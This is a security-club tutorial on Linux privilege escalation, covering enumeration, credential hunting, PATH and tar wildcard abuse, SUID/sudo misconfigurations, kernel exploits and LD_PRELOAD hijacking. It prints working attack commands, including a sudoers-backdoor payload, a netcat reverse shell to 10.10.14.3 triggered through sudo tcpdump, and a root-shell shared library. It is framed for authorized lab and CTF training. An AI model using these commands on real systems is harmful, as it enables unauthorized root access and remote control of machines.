---
title: "Linux Privilege Escalation"
date: 2026-11-01
categories: [Club]
tags: [club]
---

<style>
.lx{--surface:#ffffff;--surface-2:#f1f5f9;--text:#1f2937;--muted:#64748b;--border:#e2e8f0;--accent:#0f766e;--accent-soft:#e6f4f1;--warn:#b45309;--info:#2563eb;--code-bg:#0f172a;--code-bar:#162033;--code-border:#1e293b;--code-fg:#d6e2f0;--inline-bg:#e8eef5;--inline-fg:#0f4c5c;--shadow:0 1px 2px rgba(15,23,42,.06),0 8px 24px rgba(15,23,42,.06);--mono:ui-monospace,SFMono-Regular,Menlo,Consolas,"Liberation Mono",monospace;--sans:-apple-system,BlinkMacSystemFont,"Segoe UI",Inter,Roboto,"Helvetica Neue",Arial,sans-serif;position:relative;box-sizing:border-box;max-width:900px;margin:0 auto;padding:clamp(16px,4vw,40px);background:var(--surface);color:var(--text);font-family:var(--sans);font-size:1.02rem;line-height:1.75;border:1px solid var(--border);border-radius:16px;box-shadow:var(--shadow)}
.lx[data-theme="dark"]{--surface:#0f1829;--surface-2:#16223a;--text:#dbe4f0;--muted:#8fa0b8;--border:#1f2b42;--accent:#4fd1b8;--accent-soft:#12302f;--warn:#e0a458;--info:#7aa2f7;--code-bg:#070d19;--code-bar:#0d1626;--code-border:#1c2940;--inline-bg:#1a2740;--inline-fg:#8be0cf;--shadow:0 1px 2px rgba(0,0,0,.3),0 8px 24px rgba(0,0,0,.25)}
.lx *,.lx *::before,.lx *::after{box-sizing:border-box}
.lx-hero{position:relative;margin:0 0 1.75rem;padding:1.1rem 1.4rem 1.6rem;border-radius:14px;background:linear-gradient(135deg,#0d1627,#10302f);color:#e6edf6}
.lx-hero .lx-term{display:flex;align-items:center;gap:7px;margin-bottom:1.3rem}
.lx-hero .dot{display:inline-block;width:10px;height:10px;border-radius:50%;background:#334155}
.lx-hero .lx-term-title{margin-left:8px;font-family:var(--mono);font-size:.78rem;color:#8fa3bd}
.lx-hero .lx-prompt{margin:0 0 .5rem;font-family:var(--mono);font-size:.9rem;color:#9fb3c8}
.lx-hero .lx-prompt .u{color:#4fd1b8}
.lx-hero .lx-prompt .p{color:#8fb4f7}
.lx-hero .lx-prompt::after{content:"";display:inline-block;width:.55em;height:1.05em;margin-left:5px;background:#4fd1b8;vertical-align:-.17em;animation:lx-blink 1.2s steps(1) infinite}
.lx-hero .lx-title{margin:0;font-size:clamp(1.8rem,5vw,2.6rem);line-height:1.15;font-weight:700;letter-spacing:-.02em;color:#f8fafc}
.lx-hero .lx-sub{margin:.7rem 0 0;max-width:60ch;font-size:1rem;line-height:1.6;color:#b7c4d6}
.lx-hero .lx-chips{display:flex;flex-wrap:wrap;gap:8px;margin-top:1.2rem}
.lx-hero .lx-chips span{padding:.2rem .7rem;border:1px solid rgba(148,163,184,.35);border-radius:999px;font-size:.82rem;color:#cbd5e1}
.lx-toggle{position:absolute;top:.9rem;right:1rem;padding:.25rem .75rem;border:1px solid rgba(148,163,184,.4);border-radius:999px;background:transparent;color:#cbd5e1;font:inherit;font-size:.8rem;line-height:1.5;cursor:pointer}
.lx-toggle:hover{background:rgba(148,163,184,.15)}
.lx-toc{margin:0 0 2rem;padding:1rem 1.25rem;border:1px solid var(--border);border-radius:12px;background:var(--surface-2)}
.lx-toc .toc-title{margin:0 0 .5rem;font-weight:650;color:var(--text)}
.lx-toc ul{display:grid;grid-template-columns:1fr 1fr;gap:.1rem 1.5rem;margin:0;padding:0;list-style:none}
.lx-toc li{margin:0;padding:0}
.lx-toc a{display:block;padding:.18rem 0;color:var(--muted);font-size:.93rem;line-height:1.5;text-decoration:none}
.lx-toc a:hover{color:var(--accent)}
.lx h2{margin:2.6rem 0 1rem;padding-bottom:.55rem;border-bottom:1px solid var(--border);font-size:1.55rem;line-height:1.3;font-weight:700;letter-spacing:-.01em;color:var(--text);scroll-margin-top:16px}
.lx h2::before{content:"";display:inline-block;width:5px;height:1.05em;margin-right:.65rem;border-radius:3px;background:var(--accent);vertical-align:-.15em}
.lx h3{margin:1.8rem 0 .6rem;font-size:1.18rem;line-height:1.4;font-weight:650;color:var(--text);scroll-margin-top:16px}
.lx p{margin:.75rem 0}
.lx a{color:var(--accent)}
.lx strong{font-weight:650}
.lx ul,.lx ol{margin:.75rem 0;padding-left:1.5rem}
.lx li{margin:.3rem 0}
.lx li::marker{color:var(--accent)}
.lx blockquote{margin:1.1rem 0;padding:.6rem 1.1rem;border-left:4px solid var(--accent);border-radius:0 8px 8px 0;background:var(--accent-soft);color:var(--text)}
.lx blockquote p{margin:.3rem 0}
.lx :not(pre)>code{padding:.12em .42em;border-radius:5px;background:var(--inline-bg);color:var(--inline-fg);font-family:var(--mono);font-size:.88em;word-break:break-word}
.lx .code-card{margin:1rem 0;border:1px solid var(--code-border);border-radius:10px;overflow:hidden;background:var(--code-bg)}
.lx .code-bar{display:flex;align-items:center;justify-content:space-between;padding:.35rem .5rem .35rem .9rem;background:var(--code-bar);border-bottom:1px solid var(--code-border)}
.lx .code-lang{font-family:var(--mono);font-size:.76rem;color:#8fa3bd}
.lx .code-copy{padding:.15rem .65rem;border:1px solid #2a3a55;border-radius:6px;background:transparent;color:#b7c4d6;font:inherit;font-size:.78rem;line-height:1.6;cursor:pointer}
.lx .code-copy:hover{background:#1c2a44}
.lx .code-card .highlighter-rouge,.lx .code-card .highlight,.lx .code-card pre{margin:0;border:0;border-radius:0;background:transparent;box-shadow:none}
.lx pre{margin:1rem 0;padding:.95rem 1.1rem;overflow-x:auto;background:var(--code-bg);color:var(--code-fg);font-family:var(--mono);font-size:.88rem;line-height:1.65;tab-size:4}
.lx pre code{padding:0;border:0;background:transparent;color:inherit;font-family:inherit;font-size:inherit;word-break:normal;white-space:pre}
.lx .table-wrap{margin:1.1rem 0;overflow-x:auto;border:1px solid var(--border);border-radius:10px}
.lx table{width:100%;margin:0;border-collapse:collapse;font-size:.94rem;line-height:1.55}
.lx .table-wrap table{border:0}
.lx th,.lx td{padding:.6rem .85rem;border-bottom:1px solid var(--border);text-align:left;vertical-align:top}
.lx th{background:var(--surface-2);font-weight:650;white-space:nowrap}
.lx tr:last-child td{border-bottom:0}
.lx tbody tr:hover{background:var(--surface-2)}
.lx .callout{margin:1.2rem 0;padding:.8rem 1.1rem;border:1px solid var(--border);border-left:4px solid var(--info);border-radius:8px;background:var(--surface-2)}
.lx .callout.warn{border-left-color:var(--warn)}
.lx .callout>:first-child{margin-top:0}
.lx .callout>:last-child{margin-bottom:0}
.lx .callout p{margin:.4rem 0}
.lx details{margin:1.2rem 0;border:1px solid var(--border);border-radius:10px;background:var(--surface-2)}
.lx summary{padding:.7rem 1rem;font-weight:650;cursor:pointer;color:var(--accent)}
.lx details[open] summary{border-bottom:1px solid var(--border)}
.lx details>:not(summary){margin-left:1rem;margin-right:1rem}
.lx details>ol{padding-left:1.5rem;margin-left:1rem}
.lx-progress{position:fixed;top:0;left:0;z-index:50;width:0;height:3px;background:var(--accent);transition:width .1s linear}
.lx-top{position:fixed;right:1.2rem;bottom:1.2rem;z-index:50;padding:.45rem .9rem;border:1px solid var(--border);border-radius:999px;background:var(--surface);color:var(--accent);font:inherit;font-size:.85rem;cursor:pointer;box-shadow:var(--shadow);opacity:0;pointer-events:none;transition:opacity .2s}
.lx-top.show{opacity:1;pointer-events:auto}
.lx a:focus-visible,.lx button:focus-visible,.lx summary:focus-visible{outline:2px solid var(--accent);outline-offset:2px}
@keyframes lx-blink{50%{opacity:0}}
@media (max-width:640px){.lx{border-radius:0;font-size:1rem}.lx-toc ul{grid-template-columns:1fr}.lx-hero{padding:1rem 1rem 1.3rem}.lx-toggle{position:static;margin-top:1rem}.lx h2{font-size:1.35rem}}
@media (prefers-reduced-motion:reduce){.lx-hero .lx-prompt::after{animation:none}.lx-progress{transition:none}}
@media print{.lx-progress,.lx-top,.lx-toggle,.code-copy{display:none}.lx{border:0;box-shadow:none}}
</style>

<script>
(function () {
  'use strict';
  function ready(fn) {
    if (document.readyState !== 'loading') { fn(); }
    else { document.addEventListener('DOMContentLoaded', fn); }
  }
  function each(list, fn) { Array.prototype.forEach.call(list, fn); }
  ready(function () {
    var root = document.querySelector('.lx');
    if (!root) { return; }
    var KEY = 'lx-theme';
    var saved = null;
    try { saved = window.localStorage.getItem(KEY); } catch (e) { saved = null; }
    var dark = saved ? saved === 'dark' : !!(window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches);
    var toggle = document.createElement('button');
    toggle.type = 'button';
    toggle.className = 'lx-toggle';
    function applyTheme() {
      root.setAttribute('data-theme', dark ? 'dark' : 'light');
      toggle.textContent = dark ? 'Light mode' : 'Dark mode';
    }
    toggle.addEventListener('click', function () {
      dark = !dark;
      applyTheme();
      try { window.localStorage.setItem(KEY, dark ? 'dark' : 'light'); } catch (e) {}
    });
    var hero = root.querySelector('.lx-hero');
    (hero || root).appendChild(toggle);
    applyTheme();
    var used = {};
    function slug(text) {
      var s = text.toLowerCase().replace(/[^a-z0-9\s-]/g, '').trim().replace(/\s+/g, '-');
      return s || 'section';
    }
    each(root.querySelectorAll('h2, h3'), function (h) {
      if (!h.id) {
        var base = slug(h.textContent);
        var id = base;
        var i = 2;
        while (used[id] || document.getElementById(id)) { id = base + '-' + i; i += 1; }
        h.id = id;
      }
      used[h.id] = true;
    });
    var tocHost = document.getElementById('lx-toc');
    var h2s = root.querySelectorAll('h2');
    if (tocHost && h2s.length) {
      tocHost.className = 'lx-toc';
      var title = document.createElement('div');
      title.className = 'toc-title';
      title.textContent = 'Contents';
      var ul = document.createElement('ul');
      each(h2s, function (h) {
        var li = document.createElement('li');
        var a = document.createElement('a');
        a.href = '#' + h.id;
        a.textContent = h.textContent;
        li.appendChild(a);
        ul.appendChild(li);
      });
      tocHost.appendChild(title);
      tocHost.appendChild(ul);
    }
    each(root.querySelectorAll('table'), function (t) {
      if (t.parentNode.classList.contains('table-wrap')) { return; }
      var wrap = document.createElement('div');
      wrap.className = 'table-wrap';
      t.parentNode.insertBefore(wrap, t);
      wrap.appendChild(t);
    });
    function copyText(text, done) {
      if (navigator.clipboard && window.isSecureContext) {
        navigator.clipboard.writeText(text).then(done, function () { fallbackCopy(text, done); });
      } else { fallbackCopy(text, done); }
    }
    function fallbackCopy(text, done) {
      var ta = document.createElement('textarea');
      ta.value = text;
      ta.setAttribute('readonly', '');
      ta.style.position = 'fixed';
      ta.style.opacity = '0';
      document.body.appendChild(ta);
      ta.select();
      try { document.execCommand('copy'); done(); } catch (e) {}
      document.body.removeChild(ta);
    }
    each(root.querySelectorAll('pre'), function (pre) {
      var host = pre.closest('.highlighter-rouge') || pre;
      if (host.getAttribute('data-lx') || !host.parentNode) { return; }
      host.setAttribute('data-lx', '1');
      var match = (host.className || '').match(/language-([\w-]+)/);
      var lang = match ? match[1] : 'text';
      var card = document.createElement('div');
      card.className = 'code-card';
      var bar = document.createElement('div');
      bar.className = 'code-bar';
      var label = document.createElement('span');
      label.className = 'code-lang';
      label.textContent = lang;
      var btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'code-copy';
      btn.textContent = 'Copy';
      btn.addEventListener('click', function () {
        copyText(pre.textContent, function () {
          btn.textContent = 'Copied';
          window.setTimeout(function () { btn.textContent = 'Copy'; }, 1500);
        });
      });
      bar.appendChild(label);
      bar.appendChild(btn);
      host.parentNode.insertBefore(card, host);
      card.appendChild(bar);
      card.appendChild(host);
    });
    var progress = document.createElement('div');
    progress.className = 'lx-progress';
    var topBtn = document.createElement('button');
    topBtn.type = 'button';
    topBtn.className = 'lx-top';
    topBtn.setAttribute('aria-label', 'Back to top');
    topBtn.textContent = 'Back to top';
    topBtn.addEventListener('click', function () { window.scrollTo({ top: 0, behavior: 'smooth' }); });
    root.appendChild(progress);
    root.appendChild(topBtn);
    function onScroll() {
      var de = document.documentElement;
      var y = window.pageYOffset || de.scrollTop || 0;
      var max = de.scrollHeight - de.clientHeight;
      var p = max > 0 ? y / max : 0;
      progress.style.width = (Math.min(1, Math.max(0, p)) * 100) + '%';
      if (y > 600) { topBtn.classList.add('show'); } else { topBtn.classList.remove('show'); }
    }
    window.addEventListener('scroll', onScroll, { passive: true });
    window.addEventListener('resize', onScroll);
    onScroll();
  });
})();
</script>

<div class="lx" markdown="1">

<div class="lx-hero">
<div class="lx-term"><span class="dot"></span><span class="dot"></span><span class="dot"></span><span class="lx-term-title">bash</span></div>
<p class="lx-prompt"><span class="u">htb-student@NIX02</span>:<span class="p">~</span>$ sudo -l</p>
<p class="lx-title">Linux Privilege Escalation</p>
<p class="lx-sub">A concise, practical guide covering system enumeration, credential hunting, PATH & wildcard abuse, SUID/SGID, sudo misconfigurations, kernel exploits, and LD_PRELOAD.</p>
<div class="lx-chips"><span>Club</span><span>Security</span><span>Linux</span><span>PrivEsc</span></div>
</div>

<div id="lx-toc"></div>

## 1. Learning Objectives

By the end of this session, students should be able to:

* Enumerate system, user, network, and service information on a Linux host.
* Locate hardcoded credentials, SSH keys, and sensitive history or configuration files.
* Understand and exploit **PATH abuse** and **Wildcard abuse** in scheduled tasks.
* Identify and audit **SUID/SGID** binaries and **sudo** misconfigurations using GTFOBins.
* Understand **Kernel Exploits** and **Shared Library (`LD_PRELOAD`)** privilege escalation.

<div class="callout warn" markdown="1">

**Authorized Use Only:** All techniques in this lecture are intended strictly for authorized penetration testing, CTFs, and security auditing in isolated lab environments.

</div>

## 2. Environment Enumeration

**Privilege Escalation** is the process of moving from a low-privileged user account to a higher-privileged account (typically `root`). Thorough enumeration is the foundation of every successful escalation.

### 2.1 Identity, OS, Kernel & Hardware

Start by identifying who you are, what OS/kernel is running, and how the environment is configured:

```bash
whoami
id
hostname
cat /etc/os-release
uname -a
cat /proc/version
lscpu
echo $PATH
env
```

* `id`: Displays UID, GID, and group memberships (e.g., `sudo`, `docker`, `lxd`).
* `uname -a` & `/etc/os-release`: Reveal kernel and distribution versions (useful for kernel exploit research).
* `echo $PATH` & `env`: Show executable search paths and environment variables.

### 2.2 Users, Groups & Processes

Inspect local accounts, active processes, and members of privileged groups:

```bash
cat /etc/passwd | cut -f1 -d:
grep "sh$" /etc/passwd
cat /etc/group
getent group sudo
ps aux | grep root
ps au
```

* `grep "sh$" /etc/passwd`: Filters accounts that have an interactive login shell.
* `ps aux | grep root`: Lists processes currently running with `root` privileges.

### 2.3 Network, Storage & Writable Paths

Check network interfaces, routing, ARP tables, unmounted drives, and world-writable files/directories:

```bash
ip a
ifconfig
route
netstat -rn
arp -a
lsblk
ls -l /tmp /var/tmp /dev/shm
find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null
```

* `lsblk`: Lists block devices and unmounted partitions/drives.
* `-perm -o+w`: Finds directories or files writable by **others** (any local user).

### 2.4 Home & Hidden Files

```bash
ls /home
ls -la /home/user/
ls -la /home/user/.ssh
find / -type d -name ".*" -ls 2>/dev/null
find / -type f -name ".*" -exec ls -l {} \; 2>/dev/null | grep htb-student
```

## 3. Linux Services & Internals Enumeration

### 3.1 Scheduled Tasks, Command History & `/proc`

Check cron jobs, user command history, and running command-line arguments in `/proc`:

```bash
ls -la /etc/cron.daily/
history
find / -type f \( -name *_hist -o -name *_history \) -exec ls -l {} \; 2>/dev/null
find /proc -name cmdline -exec cat {} \; 2>/dev/null | tr " " "\n"
```

### 3.2 Installed Packages, Binaries & GTFOBins

Enumerate installed packages and check which local binaries have known privilege escalation vectors on **GTFOBins**:

```bash
sudo -v
sudo --version
ls -l /bin /usr/bin/ /usr/sbin/
apt list --installed | tr "/" " " | cut -d" " -f1,3 | sed 's/[0-9]://g' | tee -a installed_pkgs.list
for i in $(curl -s https://gtfobins.org/api.json | jq -r '.executables | keys[]'); do if grep -q "$i" installed_pkgs.list; then echo "Check for GTFO: $i";fi; done
```

### 3.3 Configuration Files, Scripts & System Call Tracing

```bash
find / -type f \( -name *.conf -o -name *.config \) -exec ls -l {} \; 2>/dev/null
find / -type f -name "*.sh" 2>/dev/null | grep -v "src\|snap\|share"
cat /etc/hosts
strace ping -c1 10.129.112.20
```

* `strace`: Traces system calls and signals made by a program (useful for spotting missing libraries or writable paths).

## 4. Credential Hunting & PATH Abuse

### 4.1 Searching for Credentials & SSH Keys

Web apps, configuration files, and `.ssh` directories frequently store plaintext passwords or private keys:

```bash
grep 'DB_USER\|DB_PASSWORD' wp-config.php
find / ! -path "*/proc/*" -iname "*config*" -type f 2>/dev/null
ls -la ~/.ssh
```

### 4.2 PATH Abuse

When a privileged script or binary calls a command without an absolute path (e.g., `ls` instead of `/bin/ls`), the shell searches directories in `$PATH` in order. Prepending `.` or a writable directory lets you hijack execution:

```bash
PATH=.:$PATH
touch ls
echo 'echo "PATH ABUSE!!"' > ls
chmod +x ls
```

<div class="callout" markdown="1">

**Mitigation:** Always specify full paths (e.g., `/bin/ls`) inside scripts and cron jobs, and avoid putting `.` in `$PATH`.

</div>

## 5. Wildcard Abuse

The shell expands wildcards (`*`, `?`, `[ ]`) into filenames **before** passing arguments to a command. If a root cron job runs a command like `tar` with `*` inside a writable directory, filenames starting with `--` are interpreted as command-line options.

### 5.1 Checking `tar` Options

```bash
man tar
# --checkpoint[=N]          Display progress messages every Nth record (default 10).
# --checkpoint-action=ACTION Run ACTION on each checkpoint.
```

### 5.2 Exploiting a Vulnerable Cron Job

Suppose `root` runs the following cron job every minute:

```bash
*/01 * * * * cd /home/htb-student && tar -zcf /home/htb-student/backup.tar.gz *
```

Create a payload script and two files named after `tar` checkpoint flags:

```bash
echo 'echo "htb-student ALL=(root) NOPASSWD: ALL" >> /etc/sudoers' > root.sh
echo "" > "--checkpoint-action=exec=sh root.sh"
echo "" > --checkpoint=1
```

Once the cron job executes, `tar` runs `sh root.sh` as `root`, granting full `sudo` privileges (`sudo -l`).

## 6. Escaping Restricted Shells

Restricted shells (`rbash`, `rksh`) limit allowed commands, directory changes (`cd`), and modifying `$PATH`. Common escape vectors include:

* **Command Injection:** Injecting extra commands via unvalidated parameters (`; /bin/bash`).
* **Command Substitution:** Executing commands inside backticks `` `bash` `` or `$(bash)`.
* **Command Chaining:** Using `;`, `&&`, `||`, or `|` to chain an unrestricted shell.
* **Environment Variables:** Modifying `PATH` or `SHELL` if they are not marked read-only (`readonly`).

## 7. SUID & SGID Binaries

When the **SUID (`4000`)** or **SGID (`2000`)** bit is set on an executable, it runs with the privileges of the file's **owner** or **group** (often `root`) rather than the user running it.

```bash
# Find SUID binaries owned by root
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null

# Find SUID and SGID binaries owned by root
find / -user root -perm -6000 -exec ls -ldb {} \; 2>/dev/null
```

Compare non-standard SUID binaries against **GTFOBins** to see if they can spawn a shell, read sensitive files, or write to `/etc/passwd`.

## 8. Sudo Rights Abuse

Always inspect what commands your user can run via `sudo`:

```bash
sudo -l
```

### Example: Exploiting `NOPASSWD: /usr/sbin/tcpdump`

Suppose `sudo -l` reveals:

```text
User sysadm may run the following commands on NIX02: 
    (root) NOPASSWD: /usr/sbin/tcpdump
```

`tcpdump` supports `-z <command>`, which executes a post-rotate command after rotating a capture file (`-G 1 -W 1`):

**1. On the Attacker machine (start listener):**

```bash
nc -lvnp 443
```

**2. On the Target machine (create reverse shell payload & trigger `tcpdump`):**

```bash
cat << 'EOF' > /tmp/.test
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.3 443 >/tmp/f
EOF
chmod +x /tmp/.test
sudo /usr/sbin/tcpdump -ln -i ens192 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```

## 9. Kernel Exploits

If the Linux kernel is outdated and unpatched, local kernel vulnerabilities (such as Dirty COW or Dirty Pipe) may allow direct escalation to `root`.

```bash
# 1. Check kernel and OS version
uname -a
cat /etc/lsb-release

# 2. Compile the matching exploit on target (or cross-compile)
gcc kernel_exploit.c -o kernel_exploit && chmod +x kernel_exploit

# 3. Execute and verify
./kernel_exploit
whoami
```

<div class="callout warn" markdown="1">

**Stability Note:** Kernel exploits can cause kernel panics or crash the target machine. Always exhaust safer configuration-based vectors (`sudo`, SUID, cron jobs) first.

</div>

## 10. Shared Library Hijacking (`LD_PRELOAD`)

Linux binaries rely on dynamically linked shared libraries (`.so`). The `LD_PRELOAD` environment variable forces a program to load a specified `.so` library **before** all others.

If `sudo -l` shows `env_keep+=LD_PRELOAD` alongside any `NOPASSWD` command (e.g., `/usr/bin/openssl`), you can preload a malicious shared object that spawns a root shell.

### Step-by-Step Exploitation

**1. Create `root.c`:**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

**2. Compile into a shared object (`.so`):**

```bash
gcc -fPIC -shared -o /tmp/root.so /tmp/root.c -nostartfiles
```

**3. Execute the allowed `sudo` binary with `LD_PRELOAD`:**

```bash
sudo LD_PRELOAD=/tmp/root.so /usr/bin/openssl
```

`_init()` executes immediately upon library load with `UID=0`, dropping you into a `root` shell.

## 11. Quick Privilege Escalation Checklist

| Vector | Key Command | What to Look For |
|--------|-------------|------------------|
| **Sudo Rights** | `sudo -l` | `NOPASSWD` binaries, `env_keep+=LD_PRELOAD` |
| **SUID / SGID** | `find / -user root -perm -4000 2>/dev/null` | Custom or GTFOBins executables |
| **Cron Jobs** | `ls -la /etc/cron*` / `cat /etc/crontab` | Writable scripts, relative paths, `*` wildcards |
| **Writable Files** | `find / -perm -o+w 2>/dev/null` | Writable `/etc/passwd`, `/etc/sudoers`, or service scripts |
| **Credentials** | `grep -rn "PASS" /var/www/ 2>/dev/null` | Hardcoded DB/SSH passwords & `.ssh` private keys |
| **Kernel / OS** | `uname -a` & `cat /etc/os-release` | Outdated kernels with known local exploits |

</div>
